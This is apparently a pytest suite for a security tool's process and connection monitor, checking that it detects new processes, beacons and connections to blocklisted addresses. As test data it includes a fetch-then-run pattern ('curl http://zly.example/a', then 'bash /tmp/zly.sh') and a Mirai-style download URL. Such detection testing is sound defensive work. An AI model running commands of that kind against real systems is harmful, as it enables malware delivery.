"""Process monitor: real processes, real sockets, no sleeping.

``poll_once()`` is synchronous, so every test here drives the monitor by hand:
prime the baseline, change the world, poll again, inspect the events.
"""

from __future__ import annotations

import os
import socket
import subprocess
import sys
import threading
import time
from dataclasses import replace
from pathlib import Path

import pytest

from aegis.models import BehaviorEvent, BehaviorKind, DetectionLayer, Indicator, IndicatorKind
from aegis.realtime.attribution import describe_process, wall_clock
from aegis.realtime.behavior import BehaviorEngine
from aegis.realtime.procmon import HAVE_PSUTIL, ProcessMonitor, _ProcInfo

try:  # pragma: no cover - mirrors the module under test
    import psutil
except ImportError:  # pragma: no cover
    psutil = None


class FakeSignatureDB:
    def __init__(self, *indicators: Indicator) -> None:
        self.indicators = list(indicators)

    def lookup_network(self, *, host=None, url=None, ip=None):
        needle = (host or ip or url or "").lower()
        for indicator in self.indicators:
            if indicator.value == needle:
                return indicator
        return None


class RecordingEngine:
    """Captures what the monitor feeds the behaviour layer."""

    def __init__(self, raises: bool = False) -> None:
        self.events: list[BehaviorEvent] = []
        self.raises = raises

    def observe(self, event):
        self.events.append(event)
        if self.raises:
            raise RuntimeError("błąd reguły")
        return []


@pytest.fixture()
def spawn():
    children: list[subprocess.Popen] = []

    def _spawn(args=("sleep", "30")) -> subprocess.Popen:
        proc = subprocess.Popen(list(args))
        children.append(proc)
        return proc

    yield _spawn

    for proc in children:
        try:
            proc.kill()
            proc.wait(timeout=5)
        except Exception:  # noqa: BLE001
            pass


@pytest.fixture()
def loopback_server():
    """A real listening socket on 127.0.0.1, so NET_CONNECT has something to find."""
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(("127.0.0.1", 0))
    server.listen(4)
    accepted: list[socket.socket] = []
    stop = threading.Event()

    def accept_loop() -> None:
        server.settimeout(0.2)
        while not stop.is_set():
            try:
                conn, _ = server.accept()
            except OSError:
                continue
            accepted.append(conn)

    thread = threading.Thread(target=accept_loop, daemon=True)
    thread.start()
    yield server.getsockname()[1]
    stop.set()
    thread.join(timeout=2)
    for conn in accepted:
        conn.close()
    server.close()


def events_of(events, kind: BehaviorKind) -> list[BehaviorEvent]:
    return [e for e in events if e.kind is kind]


# --------------------------------------------------------------------------
# Backend selection and degradation
# --------------------------------------------------------------------------
def test_backend_is_detected(config, bus):
    monitor = ProcessMonitor(config, bus, BehaviorEngine(config, bus))
    assert monitor.backend in ("psutil", "procfs", "none")
    if HAVE_PSUTIL:
        assert monitor.backend == "psutil"
    elif os.path.isdir("/proc"):  # pragma: no cover - psutil is installed here
        assert monitor.backend == "procfs"


def test_none_backend_degrades_silently(config, bus):
    monitor = ProcessMonitor(config, bus, BehaviorEngine(config, bus))
    monitor._backend = "none"                 # noqa: SLF001
    assert monitor.poll_once() == []
    monitor.start()
    assert not monitor.is_running
    assert monitor.status()["backend"] == "none"
    monitor.stop()


def test_disabled_monitor_does_not_start(config, bus):
    config.procmon_enabled = False
    monitor = ProcessMonitor(config, bus, BehaviorEngine(config, bus))
    monitor.start()
    assert not monitor.is_running
    monitor.stop()


# --------------------------------------------------------------------------
# Process lifecycle
# --------------------------------------------------------------------------
def test_first_poll_only_primes_the_baseline(config, bus):
    engine = RecordingEngine()
    monitor = ProcessMonitor(config, bus, engine)  # type: ignore[arg-type]
    assert monitor.poll_once() == []
    assert engine.events == []
    status = monitor.status()
    assert status["primed"] is True
    assert status["processes"] > 0
    assert status["polls"] == 1


def test_new_process_is_reported_as_process_start(config, bus, spawn):
    engine = RecordingEngine()
    monitor = ProcessMonitor(config, bus, engine)  # type: ignore[arg-type]
    monitor.poll_once()

    proc = spawn()
    events = monitor.poll_once()

    starts = {e.pid: e for e in events_of(events, BehaviorKind.PROCESS_START)}
    assert proc.pid in starts, "nowy proces nie został zauważony"
    event = starts[proc.pid]
    assert event.ppid == os.getpid()
    assert "sleep" in (event.process or "") or "sleep" in (event.path or "")
    assert event.extra["backend"] == monitor.backend
    # The behaviour engine really was fed.
    assert any(e.pid == proc.pid for e in engine.events)


def test_exiting_process_is_reported_as_process_stop(config, bus, spawn):
    proc = spawn()
    monitor = ProcessMonitor(config, bus, BehaviorEngine(config, bus))
    monitor.poll_once()                 # baseline: the process is alive

    proc.kill()
    proc.wait(timeout=5)
    events = monitor.poll_once()

    stops = [e.pid for e in events_of(events, BehaviorKind.PROCESS_STOP)]
    assert proc.pid in stops
    assert monitor.status()["events"] >= 1


def test_process_start_feeds_real_behaviour_rules(config, bus, spawn):
    """End to end: procmon observation -> behaviour engine state."""
    engine = BehaviorEngine(config, bus)
    monitor = ProcessMonitor(config, bus, engine)
    monitor.poll_once()
    proc = spawn()
    monitor.poll_once()
    assert engine.verdict_for(proc.pid) is not None


def test_poll_survives_a_crashing_rule(config, bus, spawn):
    engine = RecordingEngine(raises=True)
    monitor = ProcessMonitor(config, bus, engine)  # type: ignore[arg-type]
    monitor.poll_once()
    spawn()
    events = monitor.poll_once()
    assert events, "zdarzenia powinny zostać zwrócone nawet gdy reguła rzuca wyjątek"
    assert monitor.status()["errors"] >= 1


def test_poll_survives_an_unreadable_process_table(config, bus, monkeypatch):
    engine = RecordingEngine()
    monitor = ProcessMonitor(config, bus, engine)  # type: ignore[arg-type]
    monitor.poll_once()

    class Exploding:
        @property
        def info(self):
            raise RuntimeError("proces zniknął w trakcie iteracji")

    if HAVE_PSUTIL:
        monkeypatch.setattr(psutil, "process_iter", lambda *a, **k: [Exploding()])
    else:  # pragma: no cover
        monkeypatch.setattr(monitor, "_sample_processes_procfs", dict)
    assert isinstance(monitor.poll_once(), list)


@pytest.mark.skipif(not os.path.isdir("/proc"), reason="backend procfs wymaga /proc")
def test_procfs_backend_sees_processes(config, bus, spawn):
    """The stdlib-only fallback must work even though psutil is installed."""
    engine = RecordingEngine()
    monitor = ProcessMonitor(config, bus, engine)  # type: ignore[arg-type]
    monitor._backend = "procfs"               # noqa: SLF001
    monitor.poll_once()
    proc = spawn()
    events = monitor.poll_once()
    starts = {e.pid for e in events_of(events, BehaviorKind.PROCESS_START)}
    assert proc.pid in starts
    event = next(e for e in events if e.pid == proc.pid)
    assert event.process == "sleep"
    assert event.ppid == os.getpid()


# --------------------------------------------------------------------------
# Connections
# --------------------------------------------------------------------------
def _connections_readable() -> bool:
    if not HAVE_PSUTIL:
        return os.path.isfile("/proc/net/tcp")
    try:
        psutil.net_connections(kind="inet")
    except Exception:  # noqa: BLE001 - AccessDenied on locked-down systems
        return False
    return True


@pytest.mark.skipif(not _connections_readable(), reason="brak dostępu do tablicy połączeń")
def test_outbound_connection_is_reported(config, bus, loopback_server):
    engine = RecordingEngine()
    monitor = ProcessMonitor(config, bus, engine)  # type: ignore[arg-type]
    monitor.poll_once()

    client = socket.create_connection(("127.0.0.1", loopback_server), timeout=5)
    try:
        events = monitor.poll_once()
        mine = [
            e
            for e in events_of(events, BehaviorKind.NET_CONNECT)
            if e.pid == os.getpid() and e.remote_port == loopback_server
        ]
        assert mine, "połączenie wychodzące nie zostało zauważone"
        assert mine[0].remote_host == "127.0.0.1"
        # The same endpoint is not reported twice.
        again = monitor.poll_once()
        assert not [
            e
            for e in events_of(again, BehaviorKind.NET_CONNECT)
            if e.pid == os.getpid() and e.remote_port == loopback_server
        ]
    finally:
        client.close()


@pytest.mark.skipif(not _connections_readable(), reason="brak dostępu do tablicy połączeń")
def test_connection_to_a_blocklisted_address_fires_the_intel_rule(config, bus, loopback_server):
    """procmon -> behaviour -> intel, with a blocklisted loopback address."""
    db = FakeSignatureDB(
        Indicator(
            kind=IndicatorKind.IPV4,
            value="127.0.0.1",
            name="Sim.C2.Loopback",
            source="test",
        )
    )
    engine = BehaviorEngine(config, bus, db)
    monitor = ProcessMonitor(config, bus, engine, db)
    monitor.poll_once()

    client = socket.create_connection(("127.0.0.1", loopback_server), timeout=5)
    try:
        monitor.poll_once()
        verdict = engine.verdict_for(os.getpid())
        assert verdict is not None
        intel = [d for d in verdict.detections if d.layer is DetectionLayer.INTEL]
        assert intel, "reguła intel nie zadziałała"
        assert intel[0].rule == "blocklisted_connection"
        assert intel[0].threat_name == "Sim.C2.Loopback"
    finally:
        client.close()


def test_a_program_started_with_a_listed_address_is_reported(config, bus, spawn):
    """procmon -> behaviour -> a real database, for a program that connects by name."""
    from aegis.core.signatures import SignatureDB

    address = "http://zly.example.net/bin/x.sh"
    with SignatureDB(None) as db:
        db.add(Indicator(kind=IndicatorKind.URL, value=address, name="URLhaus.Mirai", source="test"))
        engine = BehaviorEngine(config, bus, db)
        monitor = ProcessMonitor(config, bus, engine, db)
        monitor.poll_once()
        child = spawn((sys.executable, "-c", "import time; time.sleep(30)", address))
        deadline = time.monotonic() + 10
        verdict = None
        while verdict is None and time.monotonic() < deadline:
            time.sleep(0.05)                  # until it has become the program it is to be
            monitor.poll_once()
            verdict = engine.verdict_for(child.pid)
            verdict = verdict if verdict and verdict.detections else None
        assert verdict is not None, "adres w poleceniu nie został zauważony"
        assert [d.threat_name for d in verdict.detections if d.layer is DetectionLayer.INTEL] == ["URLhaus.Mirai"]


@pytest.mark.parametrize(
    "raw,expected",
    [
        ("0100007F:1F90", ("127.0.0.1", 8080)),
        ("4D71D9AC:01BB", ("172.217.113.77", 443)),
        ("0100007F:0000", None),
        ("brak", None),
        ("ZZ:01BB", None),
        (
            "000080FE00000000FF7A5BDA3B0C2AFE:0050",
            ("fe80:0000:0000:0000:da5b:7aff:fe2a:0c3b", 80),
        ),
    ],
)
def test_hex_endpoint_parser(raw, expected):
    assert ProcessMonitor._parse_hex_endpoint(raw) == expected   # noqa: SLF001


# --------------------------------------------------------------------------
# Threading
# --------------------------------------------------------------------------
def test_start_and_stop_the_sampling_thread(config, bus):
    config.procmon_interval_sec = 0.1
    monitor = ProcessMonitor(config, bus, BehaviorEngine(config, bus))
    monitor.start()
    try:
        assert monitor.is_running
        monitor.start()                       # idempotent
        assert monitor.is_running
    finally:
        monitor.stop(timeout=5)
    assert not monitor.is_running
    status = monitor.status()
    assert status["polls"] >= 1
    assert status["running"] is False


def test_stop_without_start_is_safe(config, bus):
    monitor = ProcessMonitor(config, bus, BehaviorEngine(config, bus))
    monitor.stop()
    assert not monitor.is_running


def test_status_shape(config, bus):
    monitor = ProcessMonitor(config, bus, BehaviorEngine(config, bus))
    status = monitor.status()
    assert set(status) >= {
        "backend", "running", "primed", "processes", "polls", "events",
        "errors", "interval", "enabled",
    }


# --------------------------------------------------------------------------
# What the monitor has to notice on its own
# --------------------------------------------------------------------------
@pytest.fixture(params=["psutil", "procfs"])
def monitor_backend(request):
    if request.param == "psutil" and not (HAVE_PSUTIL and _connections_readable()):
        pytest.skip("brak dostępu do tablicy połączeń")
    if request.param == "procfs" and not os.path.isfile("/proc/net/tcp"):
        pytest.skip("wymaga /proc")
    return request.param


def use_backend(monitor, name: str) -> None:
    monitor._backend = name                                          # noqa: SLF001
    if name == "psutil":
        monitor._table = ""          # as on Windows, where there is no such file


def connects(events, port: int) -> list[BehaviorEvent]:
    return [e for e in events_of(events, BehaviorKind.NET_CONNECT) if e.remote_port == port]


def test_calling_the_same_server_again_counts_again(config, bus, loopback_server, monitor_backend):
    """Every address used to be reported once per process, so ``beacon_pattern``
    could never see the repetition it is looking for."""
    monitor = ProcessMonitor(config, bus, RecordingEngine())
    use_backend(monitor, monitor_backend)
    monitor.poll_once()
    seen = 0
    for _ in range(4):
        # Closed again before the monitor looks: only the system's table of
        # recently closed connections still shows it.
        socket.create_connection(("127.0.0.1", loopback_server), timeout=5).close()
        seen += len(connects(monitor.poll_once(), loopback_server))
    assert seen >= 3
    assert not connects(monitor.poll_once(), loopback_server), "stare połączenia zgłoszone ponownie"


def test_beacon_is_recognised_from_real_connections(config, bus, monkeypatch):
    """From the socket table to the rule, with only the clock made up."""
    from aegis.realtime import procmon as module

    # Other tests running at the same time would spoil the rhythm: they call 127.0.0.1, too.
    host = f"127.{os.getpid() % 250 + 1}.7.{os.getpid() // 250 % 250 + 1}"
    try:
        server = socket.create_server((host, 0))
    except OSError:                          # only Linux has more than one such address
        host, server = "127.0.0.1", socket.create_server(("127.0.0.1", 0))
    engine = BehaviorEngine(config, bus)
    monitor = ProcessMonitor(config, bus, engine)
    clock = [1_000_000.0]
    monkeypatch.setattr(module.time, "time", lambda: clock[0])
    monitor.poll_once()
    fired = set()
    with server:
        for _ in range(8):
            clock[0] += 5.0
            with socket.create_connection(server.getsockname(), timeout=5):
                called, _ = server.accept()
            monitor.poll_once()
            called.close()
            for verdict in engine.verdicts():
                fired |= {d.rule for d in verdict.detections}
    rules = {d.rule for state in engine._actors.values() for d in state.detections}  # noqa: SLF001
    assert "beacon_pattern" in rules | fired


def test_a_process_is_looked_at_again_once_it_has_become_what_it_is_there_for(config, bus):
    """It begins as a copy of whoever starts it.  Seen in that very moment, it used to
    remain a copy: nobody ever heard of the command it was started for."""
    monitor = ProcessMonitor(config, bus, RecordingEngine())
    shell = _ProcInfo(70, "bash", ppid=1, exe="/usr/bin/bash", cmdline="bash kopia.sh", create_time=1.0)
    begun = _ProcInfo(71, "bash", ppid=70, exe="/usr/bin/bash", cmdline="bash kopia.sh", create_time=5.0)
    curl = replace(begun, name="curl", exe="/usr/bin/curl", cmdline="curl http://zly.example/a")
    script = replace(begun, cmdline="bash /tmp/zly.sh")
    server = _ProcInfo(80, "postgres", ppid=1, exe="/usr/bin/postgres", cmdline="postgres: idle", create_time=2.0)

    def started(known: list[_ProcInfo], now: list[_ProcInfo]) -> list[str]:
        monitor._known = {info.pid: info for info in known}          # noqa: SLF001
        events = monitor._process_events({info.pid: info for info in now}, 9.0)      # noqa: SLF001
        return [event.cmdline for event in events if event.kind is BehaviorKind.PROCESS_START]

    for become in (curl, script):
        assert started([shell, begun], [shell, become]) == [become.cmdline]
        assert started([shell, become], [shell, become]) == []
    # A title that says what somebody is doing, and a program that has been updated.
    assert started([server], [replace(server, cmdline="postgres: SELECT")]) == []
    updated = replace(server, exe="/usr/bin/postgres (deleted)")
    assert started([server], [updated]) == started([updated], [updated]) == []


def test_incoming_connections_are_not_reported(config, bus, monitor_backend):
    """A home server is called all day long; that is not its doing."""
    with socket.create_server(("127.0.0.1", 0)) as server:
        monitor = ProcessMonitor(config, bus, RecordingEngine())
        use_backend(monitor, monitor_backend)
        monitor.poll_once()
        with socket.create_connection(server.getsockname(), timeout=5) as client:
            accepted, _ = server.accept()
            with accepted:
                # One conversation, two rows in the table: ours to the server,
                # and the server's end of it, whose "remote" is our own port.
                events = monitor.poll_once()
                assert connects(events, server.getsockname()[1])
                assert not connects(events, client.getsockname()[1])


@pytest.mark.parametrize("late", [False, True], ids=["przed-startem", "po-aktualizacji-bazy"])
def test_existing_connection_to_a_bad_address_is_reported(config, bus, loopback_server, late):
    """The implant may have been connected before protection was switched on, or
    before its server made it onto the list."""

    class Db(FakeSignatureDB):
        current = 1

        def revision(self):
            return self.current

    bad = Indicator(kind=IndicatorKind.IPV4, value="127.0.0.1", name="Sim.C2", source="test")
    db = Db() if late else Db(bad)
    engine = RecordingEngine()
    monitor = ProcessMonitor(config, bus, engine, db)
    with socket.create_connection(("127.0.0.1", loopback_server), timeout=5):
        events = monitor.poll_once()
        if late:
            assert not connects(events, loopback_server)
            db.indicators.append(bad)
            db.current = 2
            events = monitor.poll_once()
        assert connects(events, loopback_server)
        assert not connects(monitor.poll_once(), loopback_server), "tylko raz"


def test_ipv4_behind_an_ipv6_socket_is_recognised():
    from aegis.realtime.procmon import _plain_host

    assert _plain_host("::ffff:203.0.113.7") == "203.0.113.7"
    assert _plain_host("0000:0000:0000:0000:0000:ffff:cb00:7107") == "203.0.113.7"
    assert _plain_host("fe80::1%eth0") == "fe80::1"
    assert _plain_host("host.example") == "host.example"


def test_restart_does_not_leave_a_second_thread(config, bus, monkeypatch):
    """stop() gives up waiting after a while; the old thread must stay stopped."""
    import threading

    config.procmon_interval_sec = 0.2
    monitor = ProcessMonitor(config, bus, RecordingEngine())
    release, entered = threading.Event(), threading.Event()

    def slow_poll():
        entered.set()
        release.wait(10)
        return []

    monkeypatch.setattr(monitor, "poll_once", slow_poll)
    monitor.start()
    assert entered.wait(5)
    old = monitor._thread                                            # noqa: SLF001
    monitor.stop(timeout=0.05)
    assert old.is_alive()
    monitor.start()
    release.set()
    old.join(5)
    assert not old.is_alive(), "poprzedni wątek ożył razem z nowym"
    monitor.stop()


def test_start_times_are_the_ones_everybody_uses(config, bus, spawn):
    """They tell a recycled pid apart, and are compared with those of other modules."""
    proc = spawn()
    known = describe_process(proc.pid).created
    for backend in ["procfs"] + (["psutil"] if psutil is not None else []):
        monitor = ProcessMonitor(config, bus, RecordingEngine())
        monitor._backend = backend                                   # noqa: SLF001
        started = monitor._sample_processes()[proc.pid].create_time  # noqa: SLF001
        assert started == known and abs(wall_clock(started) - time.time()) < 30


@pytest.mark.skipif(not os.path.isfile("/proc/net/tcp"), reason="wymaga /proc/net/tcp")
def test_brief_calls_are_noticed_and_put_down_to_their_author(config, bus, loopback_server):
    """The full sample is taken every two seconds; a call may last half of one."""
    monitor = ProcessMonitor(config, bus, RecordingEngine())
    monitor.poll_once()
    with socket.create_connection(("127.0.0.1", loopback_server), timeout=5):
        found = connects(monitor.poll_connections(), loopback_server)
    assert [event.pid for event in found] == [os.getpid()]
    assert not connects(monitor.poll_connections(), loopback_server), "ta sama rozmowa"
    assert not connects(monitor.poll_once(), loopback_server)


@pytest.mark.skipif(not os.path.isfile("/proc/net/tcp"), reason="wymaga /proc/net/tcp")
def test_the_kernel_remembers_when_a_connection_was_closed(config, bus, loopback_server):
    monitor = ProcessMonitor(config, bus, RecordingEngine())
    monitor.poll_once()
    socket.create_connection(("127.0.0.1", loopback_server), timeout=5).close()
    closed = time.time()
    time.sleep(1.2)
    found = connects(monitor.poll_once(), loopback_server)
    assert len(found) == 1 and abs(found[0].timestamp - closed) < 0.3


def test_ordinary_bulk_work_raises_no_alarm(config, bus):
    """Unpacking an archive is on record, but it is not an alert."""
    from aegis.events import EventType

    engine = BehaviorEngine(config, bus)
    for number in range(60):
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_CREATE, path=f"/dom/{number}.txt", size=100, entropy=4.0,
                pid=77, process="unzip2",
            )
        )
    assert {d.rule for d in engine.verdict_for(77).detections} == {"mass_file_modify"}
    assert not bus.history(types={EventType.BEHAVIOR_ALERT})


@pytest.mark.skipif(not os.path.isfile("/proc/net/tcp"), reason="wymaga /proc/net/tcp")
def test_stopping_a_server_does_not_turn_its_callers_into_calls(config, bus):
    """What it leaves behind is listed for another minute.  ESP32 boards reporting in
    every few seconds would have looked like a signal to a command server."""
    monitor = ProcessMonitor(config, bus, RecordingEngine())
    server = socket.create_server(("127.0.0.1", 0))
    port = server.getsockname()[1]
    callers = []
    try:
        monitor.poll_once()
        for _ in range(4):
            caller = socket.create_connection(("127.0.0.1", port), timeout=5)
            callers.append((caller, caller.getsockname()[1]))
            accepted, _address = server.accept()
            accepted.close()                 # whoever hangs up first is left with it
            caller.recv(1)
            caller.close()
        monitor.poll_connections()
    finally:
        server.close()
    left = Path("/proc/net/tcp").read_text().count(f":{port:04X} ")
    assert left >= 4, "test miał zostawić zamknięte połączenia"
    events = monitor.poll_connections() + monitor.poll_once()
    ours = {local for _socket, local in callers}
    assert not [event for event in events if event.remote_port in ours]
